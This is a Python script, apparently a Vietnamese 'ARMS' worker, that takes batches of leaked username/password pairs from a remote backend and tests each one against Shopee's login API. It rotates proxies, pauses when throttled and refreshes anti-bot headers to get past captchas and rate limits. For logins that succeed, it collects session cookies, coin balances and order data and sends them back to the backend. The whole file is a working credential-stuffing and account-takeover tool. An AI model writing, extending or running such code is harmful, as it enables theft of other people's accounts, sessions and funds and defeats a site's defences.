import argparse
import concurrent.futures
import ctypes
import os
import secrets
import string
import sys
import threading
import time
from pathlib import Path
from typing import Any, Dict, Optional

if hasattr(sys.stdout, "reconfigure"):
    try:
        sys.stdout.reconfigure(encoding="utf-8")
    except Exception:
        pass

BASE_DIR = Path(__file__).resolve().parent
if str(BASE_DIR) not in sys.path:
    sys.path.insert(0, str(BASE_DIR))

from curl_cffi import requests as cffi_requests

from checker_engine.arms_config import get_arms_api_config
from checker_engine.header_pool import HeaderPoolManager
from checker_engine.header_refresher import HeaderRefresher
from checker_engine.logger import get_logger
from checker_engine.proxy_manager import ProxyManager
from checker_engine.shopee_api import (
    check_account_sync,
    get_order_checkout_list_sync,
    get_user_coins_summary_sync,
)

logger = get_logger()

_CFG_API_URL, _CFG_API_KEY = get_arms_api_config()
DEFAULT_API_URL = os.getenv("ARMS_API_URL", _CFG_API_URL)
DEFAULT_API_KEY = os.getenv("ARMS_API_KEY", _CFG_API_KEY)


def gen_random_token(length: int = 32) -> str:
    """Sinh chuỗi ngẫu nhiên 32 ký tự alphanumeric cho SPC_F và csrftoken."""
    chars = string.ascii_letters + string.digits
    return "".join(secrets.choice(chars) for _ in range(length))


class ShopeeArmsSyncWorker:
    def __init__(
        self,
        api_url: str = DEFAULT_API_URL,
        api_key: str = DEFAULT_API_KEY,
        delay: float = 0.8,
        concurrency: int = 2,
        keep_awake: bool = False,
        proxy_file: Optional[str] = None,
        proxy_provider: Optional[str] = None,
        proxy_api_key: Optional[str] = None,
        rotate_after: int = 50,
        scan_orders: bool = False,
    ):
        self.api_url = api_url.rstrip("/")
        self.api_key = api_key
        self.delay = delay
        self.concurrency = max(1, concurrency)
        self.keep_awake = keep_awake
        self.scan_orders = scan_orders
        self.profile = "SAFE"
        self.header_mgr = HeaderPoolManager()
        self.refresher = HeaderRefresher()
        self.proxy_mgr: Optional[ProxyManager] = None
        if proxy_file or (proxy_provider and proxy_api_key):
            self.proxy_mgr = ProxyManager(
                proxies_file=proxy_file or "",
                rotate_provider=proxy_provider,
                rotate_api_key=proxy_api_key,
                rotate_after_n_requests=rotate_after,
            )
            if not self.proxy_mgr.has_proxies():
                self.proxy_mgr = None

        self.is_running = True
        self._lock = threading.Lock()
        self._rate_lock = threading.Lock()
        self._last_req_time = 0.0
        self._min_req_interval = max(0.08, delay / max(1, concurrency))
        self._cooldown_until = 0.0
        self._consecutive_captchas = 0
        self._consecutive_wrong_pass = 0
        self._last_heal_time = 0.0
        self._heal_cooldown_sec = 60.0
        self._heartbeat_thread: Optional[threading.Thread] = None

    def _apply_windows_keep_awake(self, enabled: bool) -> None:
        if sys.platform != "win32":
            return
        try:
            ES_CONTINUOUS = 0x80000000
            ES_SYSTEM_REQUIRED = 0x00000001
            flags = (ES_CONTINUOUS | ES_SYSTEM_REQUIRED) if enabled else ES_CONTINUOUS
            ctypes.windll.kernel32.SetThreadExecutionState(flags)
        except Exception:
            pass

    def _headers(self) -> Dict[str, str]:
        return {
            "Content-Type": "application/json",
            "x-arms-api-key": self.api_key,
        }

    def send_heartbeat(self) -> bool:
        """Gửi tín hiệu trực chiến định kỳ về Backend ARMS và tự động đồng bộ cấu hình tốc độ (Hot-Reload)."""
        url = f"{self.api_url}/accounts/checker/heartbeat"
        try:
            resp = cffi_requests.post(
                url,
                json={
                    "worker_name": "Shopee_ARMS_Worker_V25",
                    "active_threads": self.concurrency,
                    "delay": self.delay,
                },
                headers=self._headers(),
                timeout=5,
            )
            if resp.status_code in (200, 201):
                try:
                    data = resp.json()
                    cfg = data.get("runtime_config")
                    is_session_running = bool(data.get("is_running", False))
                    if isinstance(cfg, dict):
                        new_threads = max(1, min(10, int(cfg.get("concurrency", self.concurrency))))
                        new_delay = max(0.05, min(5.0, float(cfg.get("delay", self.delay))))
                        new_keep_awake = bool(cfg.get("keep_awake", self.keep_awake))
                        new_profile = str(cfg.get("profile", self.profile))

                        changed = (
                            new_threads != self.concurrency
                            or abs(new_delay - self.delay) > 0.001
                            or new_keep_awake != self.keep_awake
                            or new_profile != self.profile
                        )
                        if changed:
                            self.concurrency = new_threads
                            self.delay = new_delay
                            self.keep_awake = new_keep_awake
                            self.profile = new_profile
                            self._min_req_interval = max(0.08, self.delay / max(1, self.concurrency))
                            logger.info(
                                f"[Worker] ⚙️ Hot-Reload cấu hình từ Dashboard: Profile={self.profile}, Threads={self.concurrency}, Delay={self.delay}s, KeepAwake={self.keep_awake}"
                            )
                        self._apply_windows_keep_awake(self.keep_awake and is_session_running)
                except Exception:
                    pass
                return True
            return False
        except Exception as e:
            logger.debug(f"[Worker] Không thể gửi heartbeat tới Backend: {e}")
            return False

    def lease_accounts(self, batch_size: int = 10) -> Optional[Dict[str, Any]]:
        url = f"{self.api_url}/accounts/checker/lease"
        try:
            resp = cffi_requests.post(
                url,
                json={"batch_size": batch_size},
                headers=self._headers(),
                timeout=10,
            )
            if resp.status_code in (200, 201):
                return resp.json()
            if resp.status_code == 401:
                logger.error("[Worker] ❌ Lỗi xác thực API Key ARMS. Vui lòng kiểm tra lại x-arms-api-key.")
            else:
                logger.warning(f"[Worker] Lease API returned status {resp.status_code}: {resp.text}")
        except Exception as e:
            logger.debug(f"[Worker] Chưa kết nối được Backend ARMS ({url}): {e}")
        return None

    def report_single(self, result_payload: Dict[str, Any]) -> bool:
        url = f"{self.api_url}/accounts/checker/report-single"
        try:
            resp = cffi_requests.post(
                url,
                json=result_payload,
                headers=self._headers(),
                timeout=10,
            )
            return resp.status_code in (200, 201)
        except Exception as e:
            logger.error(f"[Worker] Lỗi khi gửi kết quả về Backend: {e}")
            return False

    def build_shopee_request(self, base_header: Dict[str, Any]):
        random_spc_f = gen_random_token(32)
        random_csrf = gen_random_token(32)

        req_headers = {
            "accept": "application/json",
            "accept-language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
            "content-type": "application/json",
            "origin": "https://shopee.vn",
            "referer": "https://shopee.vn/buyer/login?next=https%3A%2F%2Fshopee.vn%2F",
            "sec-ch-ua": base_header.get("sec_ch_ua", '"Not=A?Brand";v="99", "Google Chrome";v="120", "Chromium";v="120"'),
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "user-agent": base_header.get(
                "user_agent",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            ),
            "x-api-source": "pc",
            "x-requested-with": "XMLHttpRequest",
            "x-shopee-language": "vi",
            "x-csrftoken": random_csrf,
            "x-sap-sec": base_header.get("x_sap_sec", ""),
            "af-ac-enc-sz-token": base_header.get("af_ac_enc_sz_token", ""),
        }
        req_cookies = {"csrftoken": random_csrf, "SPC_F": random_spc_f}
        return req_headers, req_cookies, random_spc_f, random_csrf

    def check_single_account(self, acc: Dict[str, Any], base_header: Dict[str, Any]) -> bool:
        username = acc.get("username")
        email = acc.get("email") or username
        password = acc.get("password", "")

        if not password or len((email or username or "").strip()) < 5:
            reason_msg = "Không có mật khẩu" if not password else "Username quá ngắn (<5 ký tự)"
            logger.warning(f"[{username}] Bỏ qua kiểm tra API Shopee: {reason_msg}.")
            self.report_single({
                "username": username,
                "email": email,
                "status": "WRONG_PASS",
                "error_code": 2,
                "error_msg": reason_msg,
                "coins": 0,
                "elapsed_ms": 0,
                "raw_response": {"error": 2, "error_msg": reason_msg},
            })
            return True

        # Global Circuit-Breaker & Rate Pacing
        if self.delay > 0:
            with self._rate_lock:
                now = time.time()
                if now < self._cooldown_until:
                    wait_cd = self._cooldown_until - now
                    logger.info(f"[CircuitBreaker] Đang chờ hết thời gian hạ nhiệt IP ({wait_cd:.1f}s)...")
                    time.sleep(wait_cd)
                    now = time.time()
                elapsed_since_last = now - self._last_req_time
                if elapsed_since_last < self._min_req_interval:
                    time.sleep(self._min_req_interval - elapsed_since_last)
                self._last_req_time = time.time()

        active_proxy = None
        if self.proxy_mgr:
            self.proxy_mgr.maybe_rotate_ip_sync()
            active_proxy = self.proxy_mgr.get_proxy()

        req_headers, req_cookies, _, _ = self.build_shopee_request(base_header)

        t0 = time.time()
        res = check_account_sync(
            email=email,
            password_plain=password,
            headers=req_headers,
            cookies=req_cookies,
            proxy=active_proxy,
            username=username,
            timeout=15,
        )
        elapsed_ms = int((time.time() - t0) * 1000)

        if self.proxy_mgr and active_proxy:
            self.proxy_mgr.report_result(
                active_proxy,
                ok=(res.error_code not in (89, 1, 429, -1)),
                reason=f"code_{res.error_code}",
            )

        if res.error_code == 2 and self.delay > 0 and not self.proxy_mgr:
            with self._lock:
                self._consecutive_wrong_pass += 1
                cw = self._consecutive_wrong_pass
                if cw >= 5:
                    pause_wp = 5.0 if (cw % 5 == 0) else 2.0
                    now_wp = time.time()
                    if self._cooldown_until < now_wp + pause_wp:
                        self._cooldown_until = now_wp + pause_wp
            time.sleep(1.2)
        elif res.error_code in (0, 9, 98, 25):
            with self._lock:
                self._consecutive_wrong_pass = 0

        # Auto-Heal + Proxy Rotation + IP Circuit Breaker khi gặp mã 89 / 1 / 429
        retry_round = 0
        while res.error_code in (89, 1, 429) and retry_round < 3:
            retry_round += 1
            logger.warning(f"[Worker] ⚠️ Gặp mã {res.error_code} trên [{username}] (Lần {retry_round}/3)! Kích hoạt phục hồi...")

            if self.proxy_mgr:
                # Có Proxy Pool -> xoay ngay IP khác thay vì ngủ 60s!
                self.proxy_mgr.force_rotate_on_error_sync()
                active_proxy = self.proxy_mgr.get_proxy()
                time.sleep(1.5)
            else:
                with self._lock:
                    self._consecutive_captchas += 1
                    self._consecutive_wrong_pass = 0
                    now = time.time()
                    cooldown_sec = min(90.0, 55.0 + retry_round * 10.0)
                    if self._cooldown_until < now + cooldown_sec:
                        self._cooldown_until = now + cooldown_sec
                        logger.warning(f"[CircuitBreaker] Tạm dừng {cooldown_sec:.0f}s để Shopee mở khóa Rate-Limit IP...")
                if self._cooldown_until > time.time():
                    time.sleep(max(1.0, self._cooldown_until - time.time()))

            if res.error_code == 1 or not self.header_mgr.get_best_header():
                with self._lock:
                    if time.time() - self._last_heal_time >= self._heal_cooldown_sec:
                        self._last_heal_time = time.time()
                        try:
                            import asyncio

                            new_session = asyncio.run(self.refresher.capture_one_session("Auto_Heal_Session"))
                            if new_session:
                                self.header_mgr.load_pool()
                                logger.info("[Worker] ✅ Đã cập nhật Session Security mới lên đầu HeaderPool!")
                        except Exception as ex:
                            logger.error(f"[Worker] Lỗi khi chạy Auto-Heal: {ex}")

            fresh_base = self.header_mgr.get_best_header() or base_header
            req_headers, req_cookies, _, _ = self.build_shopee_request(fresh_base)
            t_retry = time.time()
            res = check_account_sync(
                email=email,
                password_plain=password,
                headers=req_headers,
                cookies=req_cookies,
                proxy=active_proxy,
                username=username,
                timeout=15,
            )
            elapsed_ms = int((time.time() - t_retry) * 1000)
            if self.proxy_mgr and active_proxy:
                self.proxy_mgr.report_result(active_proxy, ok=(res.error_code not in (89, 1, 429, -1)), reason=f"retry_{res.error_code}")

        if res.error_code not in (89, 1, 429, -1):
            with self._lock:
                self._consecutive_captchas = 0

        # Lấy Shopee Xu, Order (tùy chọn ARMS-E13) và Cookie sống nếu LIVE
        coins = 0
        fresh_cookies_str = ""
        orders_info: Dict[str, Any] = {}
        if res.error_code == 0:
            if res.cookies:
                fresh_cookies_str = "; ".join(f"{k}={v}" for k, v in res.cookies.items() if k and v)
            try:
                coin_data = get_user_coins_summary_sync(
                    email=email,
                    cookies=res.cookies,
                    headers=req_headers,
                    proxy=active_proxy,
                    timeout=5,
                )
                coins = coin_data.get("user_coins", 0)
            except Exception:
                pass
            if self.scan_orders and res.cookies:
                try:
                    orders_info = get_order_checkout_list_sync(
                        email=email,
                        cookies=res.cookies,
                        headers=req_headers,
                        proxy=active_proxy,
                        timeout=6,
                    )
                except Exception:
                    pass

        raw_resp = dict(res.response_raw) if isinstance(res.response_raw, dict) else res.response_raw
        if orders_info and isinstance(raw_resp, dict):
            raw_resp["orders_summary"] = orders_info

        report_payload: Dict[str, Any] = {
            "username": username,
            "email": email,
            "status": res.status.value,
            "error_code": res.error_code,
            "error_msg": res.error_msg,
            "coins": coins,
            "elapsed_ms": elapsed_ms,
            "raw_response": raw_resp,
        }
        if fresh_cookies_str:
            report_payload["fresh_cookies"] = fresh_cookies_str

        for attempt in range(3):
            if self.report_single(report_payload):
                break
            time.sleep(0.3 * (attempt + 1))

        logger.info(f"[Worker] [{username}] -> {res.status.value} (Code: {res.error_code}, Coins: {coins}, {elapsed_ms}ms)")
        if self.delay > 0:
            time.sleep(self.delay)
        return True

    def run_once(self) -> int:
        batch_size = max(5, self.concurrency * 2)
        lease_data = self.lease_accounts(batch_size=batch_size)
        if not lease_data or not lease_data.get("is_running"):
            return 0

        accounts = lease_data.get("accounts", [])
        if not accounts:
            return 0

        logger.info(f"[Worker] Nhận lô {len(accounts)} tài khoản (Phiên: {lease_data.get('session_id')}) - {self.concurrency} luồng")
        base_header = self.header_mgr.get_best_header()

        if self.concurrency > 1 and len(accounts) > 1:
            with concurrent.futures.ThreadPoolExecutor(max_workers=self.concurrency) as executor:
                futures = [executor.submit(self.check_single_account, acc, base_header) for acc in accounts]
                for fut in concurrent.futures.as_completed(futures):
                    try:
                        fut.result()
                    except Exception as exc:
                        logger.error(f"[Worker] Lỗi trong luồng kiểm tra tài khoản: {exc}")
            return len(accounts)

        for acc in accounts:
            self.check_single_account(acc, base_header)
        return len(accounts)

    def _heartbeat_loop(self):
        while self.is_running:
            try:
                self.send_heartbeat()
            except Exception:
                pass
            time.sleep(5.0)

    def start_loop(self):
        proxy_info = f", ProxyPool={self.proxy_mgr.get_health_summary()['total']}" if self.proxy_mgr else ", DirectIP"
        logger.info(f"🚀 Shopee ARMS Sync Worker V2.5 đã khởi động! (Backend: {self.api_url}, {self.concurrency} luồng{proxy_info})")
        self.send_heartbeat()
        self._heartbeat_thread = threading.Thread(target=self._heartbeat_loop, daemon=True)
        self._heartbeat_thread.start()

        while self.is_running:
            try:
                processed = self.run_once()
                if processed == 0:
                    time.sleep(2.0)
            except KeyboardInterrupt:
                self.is_running = False
                logger.info("[Worker] Nhận tín hiệu dừng từ người dùng.")
                break
            except Exception as e:
                logger.error(f"[Worker] Lỗi trong vòng lặp: {e}")
                time.sleep(3.0)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Shopee ARMS Sync Worker V2.5 (Proxy Pool + Order Scanner)")
    parser.add_argument("--api-url", default=DEFAULT_API_URL, help="Backend ARMS API URL")
    parser.add_argument("--api-key", default=DEFAULT_API_KEY, help="ARMS API Key")
    parser.add_argument("--delay", type=float, default=0.8, help="Delay giữa các nick (giây, mặc định SAFE: 0.8)")
    parser.add_argument("--concurrency", "--threads", type=int, default=2, help="Số luồng song song")
    parser.add_argument("--proxy-file", default="", help="Đường dẫn file proxies.txt (ip:port hoặc ip:port:user:pass)")
    parser.add_argument("--proxy-provider", default="", help="API xoay IP: tmproxy|shoplike|wwproxy|kiotproxy|tinsoft")
    parser.add_argument("--proxy-api-key", default="", help="API Key của nhà cung cấp proxy xoay")
    parser.add_argument("--rotate-after", type=int, default=50, help="Xoay IP sau mỗi N requests")
    parser.add_argument("--scan-orders", action="store_true", help="Quét thêm số đơn hàng Shopee cho nick LIVE (ARMS-E13)")
    parser.add_argument("--once", action="store_true", help="Chạy một lượt rồi thoát")

    args = parser.parse_args()
    worker = ShopeeArmsSyncWorker(
        api_url=args.api_url,
        api_key=args.api_key,
        delay=args.delay,
        concurrency=args.concurrency,
        proxy_file=args.proxy_file or None,
        proxy_provider=args.proxy_provider or None,
        proxy_api_key=args.proxy_api_key or None,
        rotate_after=args.rotate_after,
        scan_orders=args.scan_orders,
    )
    if args.once:
        worker.run_once()
    else:
        worker.start_loop()
